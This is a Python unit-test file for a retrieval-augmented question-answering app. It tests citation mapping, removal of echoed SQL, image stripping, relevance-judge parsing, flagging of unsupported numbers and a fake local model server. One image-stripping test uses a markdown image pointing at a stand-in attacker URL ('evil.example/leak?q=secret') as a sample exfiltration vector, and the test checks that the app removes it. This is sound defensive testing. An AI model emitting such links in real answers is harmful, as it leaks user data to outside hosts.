"""From evidence to a checked answer: citations, what could not be copied, images, and the judge."""

from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json
import threading
import unittest
from unittest import mock

from rag.answer import budget, respond, ungrounded, without_images
from rag.config import candidates, default_model
from rag.judge import flag_cut_off, parse_context
from rag.models import chat, without_echoed_sql
from rag.tables import CUT_OFF


RAW = 'SQL: SELECT "module", COUNT(*) FROM jobs GROUP BY 1\n| module | count |\n| --- | --- |\n| hr | 2 |'
TABLE = "| Module | Count |\n| --- | --- |\n| hr | 2 |"


class EchoedSql(unittest.TestCase):
    def test_copy_dropped_when_answer_has_its_own_table(self):
        out = without_echoed_sql(f"Jobs per module [x::sql]:\n{RAW}\n\n{TABLE}\n\nSource: 1")
        self.assertNotIn("SQL:", out)
        self.assertEqual(out.count("| --- | --- |"), 1)
        self.assertIn("Jobs per module", out)
        self.assertIn("Source: 1", out)

    def test_rows_kept_as_a_table_when_there_is_no_other(self):
        out = without_echoed_sql(f"Jobs per module:\n{RAW}\nDone.")
        self.assertNotIn("SQL:", out)
        self.assertIn("\n\n| module | count |", out)
        self.assertIn("| hr | 2 |", out)

    def test_text_without_sql_is_unchanged(self):
        self.assertEqual(without_echoed_sql("Plain answer [a.md::1]"), "Plain answer [a.md::1]")


class WithoutImages(unittest.TestCase):
    def test_remote_images_become_text(self):
        text, n = without_images("Balance 50 ![](https://via.placeholder.com/600?text=x) and "
                                 "![chart](http://evil.example/leak?q=secret \"t\") done")
        self.assertEqual(n, 2)
        self.assertNotIn("http", text)
        self.assertEqual(text, "Balance 50 [image not shown] and [image not shown: chart] done")

    def test_links_and_citations_are_kept(self):
        text = "See [the FAQ](https://www.mas.gov.sg) and [faq.md::line=3]."
        self.assertEqual(without_images(text), (text, 0))


class ParseContext(unittest.TestCase):
    def test_precision_is_the_share_of_relevant_passages(self):
        out = parse_context('Sure: {"relevant": [3, 1, "2", 9], "sufficient": "partly", "reason": " covers J9 "}', 4)
        self.assertEqual(out, {"relevant": [1, 2, 3], "precision": 0.75, "first_relevant": 1,
                               "sufficient": "partly", "reason": "covers J9"})

    def test_nothing_relevant(self):
        out = parse_context('{"relevant": [], "sufficient": "no", "reason": "off topic"}', 3)
        self.assertEqual((out["precision"], out["first_relevant"]), (0.0, None))

    def test_malformed_ratings_are_refused(self):
        for raw in ('{"relevant": "1", "sufficient": "yes", "reason": ""}',
                    '{"relevant": [1], "sufficient": "maybe", "reason": ""}',
                    '{"relevant": [1], "sufficient": "yes"}', "no json"):
            with self.subTest(raw=raw), self.assertRaises(ValueError):
                parse_context(raw, 2)


SCORE = {"overall": "supported", "correctness": 5, "groundedness": 5, "citation_support": 5,
         "correction_required": False, "likely_issue": "none", "rationale": "All rows match.", "reasons": {}}


def row(location, text="Residents live in Singapore.", **extra):
    return {"location": location, "text": text, "source_file": "a.md", "source_connector": "markdown", "part": 1, **extra}


class Answers(unittest.TestCase):
    def test_short_numbers_become_exact_locations(self):
        rows = [row("a.md::line=1"), row("b.md::line=2")]
        model = mock.Mock(model="m")
        model.answer.return_value = "They do [S1]. Also [S1, S2] but not [S9]."
        answer = respond(model, "Who?", rows)["answer"]
        self.assertEqual(answer, "They do [a.md::line=1]. Also [a.md::line=1][b.md::line=2] but not [S9].")
        self.assertIn("[S2] (source: b.md::line=2)", model.answer.call_args.args[1])

    def test_table_results_alone_need_no_model(self):
        model = mock.Mock()
        out = respond(model, "How many?", [row("t::sql", "| 5 |", source_connector="sql_table")])
        self.assertEqual((out["status"], out["answer"]), ("calculated", "| 5 | [t::sql]"))
        model.answer.assert_not_called()

    def test_numbers_and_codes_missing_from_the_evidence_are_flagged(self):
        rows = [row("a::1", "Cell C29 holds 1,250 for 2024.")]
        self.assertEqual(ungrounded("C29 is 1250 in 2024 [a::1].", rows), [])
        self.assertEqual(ungrounded("C20 is 1,520.", rows), ["C20", "1,520"])

    def test_the_budget_drops_duplicates_and_keeps_order(self):
        rows = [row("a::1", "x"), row("a::1", "x"), row("a::2", "y" * 50_000), row("a::3", "z")]
        self.assertEqual([r["location"] for r in budget(rows, 5)], ["a::1"])

    def test_a_cut_off_result_cannot_be_judged_complete(self):
        score = flag_cut_off(dict(SCORE), [{"text": "SQL: q\n" + CUT_OFF}])
        self.assertEqual((score["overall"], score["correctness"], score["correction_required"]),
                         ("partly_supported", 3, True))
        self.assertEqual(flag_cut_off(dict(SCORE), [{"text": "all rows"}]), SCORE)

    def test_online_models_are_refused_by_default(self):
        with mock.patch.dict("os.environ", {"RAG_ALLOW_HOSTED_ANSWER": "", "ANTHROPIC_API_KEY": "x"}):
            with self.assertRaisesRegex(ValueError, "disabled"):
                chat("anthropic:haiku").complete("hello")


class FakeServer(BaseHTTPRequestHandler):
    """The part of llama-server and vLLM the app uses."""

    seen, content = [], "It opens at 9:30 [S1]."

    def do_GET(self):
        self.reply({"data": [{"id": "qwen"}]})

    def do_POST(self):
        sent = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
        FakeServer.seen.append((self.path, self.headers.get("Authorization"), sent))
        if self.headers.get("Authorization") != "Bearer secret":
            return self.reply({"error": "no key"}, 401)
        self.reply({"choices": [{"message": {"content": FakeServer.content, "reasoning_content": "hm"}}],
                    "usage": {"prompt_tokens": 5, "completion_tokens": 7}})

    def reply(self, data, code=200):
        self.send_response(code)
        self.end_headers()
        self.wfile.write(json.dumps(data).encode())

    def log_message(self, *_):
        pass


class ModelServer(unittest.TestCase):
    def setUp(self):
        server = ThreadingHTTPServer(("127.0.0.1", 0), FakeServer)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        self.addCleanup(server.server_close)
        self.addCleanup(server.shutdown)
        FakeServer.seen, FakeServer.content = [], "It opens at 9:30 [S1]."
        self.env = {"RAG_MODEL_SERVER": f"http://127.0.0.1:{server.server_port}/v1/", "RAG_MODEL_SERVER_KEY": "secret",
                    "RAG_MODEL_SERVER_NAME": "", "http_proxy": "http://127.0.0.1:1"}  # a proxy must never see the evidence
        self.enterContext(mock.patch.dict("os.environ", self.env))

    def test_it_becomes_the_default_and_answers_with_citations(self):
        self.assertEqual((default_model(), candidates("judge")[0]), ("server", "server"))
        self.assertNotIn("server", candidates("embedding"))
        out = respond(chat(), "When?", [row("a.md::line=1", "The office opens at 9:30.")])
        self.assertEqual(out["answer"], "It opens at 9:30 [a.md::line=1].")
        path, _, sent = FakeServer.seen[0]
        self.assertEqual((path, sent["model"], sent["chat_template_kwargs"]), ("/v1/chat/completions", "qwen", {"enable_thinking": True}))

    def test_an_answer_lost_in_reasoning_is_asked_again_without_it(self):
        FakeServer.content = ""
        with self.assertRaises(ValueError):
            chat().answer("When?", "x")
        self.assertEqual([s[2]["chat_template_kwargs"]["enable_thinking"] for s in FakeServer.seen], [True, False])

    def test_problems_are_explained(self):
        with mock.patch.dict("os.environ", {"RAG_MODEL_SERVER_KEY": "wrong"}), self.assertRaisesRegex(RuntimeError, "RAG_MODEL_SERVER_KEY"):
            chat().complete("x")
        with mock.patch.dict("os.environ", {"RAG_MODEL_SERVER": "http://127.0.0.1:1/v1"}), self.assertRaisesRegex(RuntimeError, "cannot be reached"):
            chat().complete("x")
        with mock.patch.dict("os.environ", {"RAG_MODEL_SERVER": "gpu:8080"}), self.assertRaisesRegex(ValueError, "must start with"):
            default_model()


class DefaultModel(unittest.TestCase):
    def test_the_first_downloaded_model_is_used_when_the_default_is_absent(self):
        with mock.patch.dict("os.environ", {"RAG_MODEL_SERVER": ""}):
            with mock.patch("rag.config.ready", side_effect=lambda key: key == "disk:qwen3-1.7b"):
                self.assertEqual(default_model(), "disk:qwen3-1.7b")
            with mock.patch("rag.config.ready", return_value=False):
                self.assertEqual(default_model(), "disk:qwen3-8b")


if __name__ == "__main__":
    unittest.main()
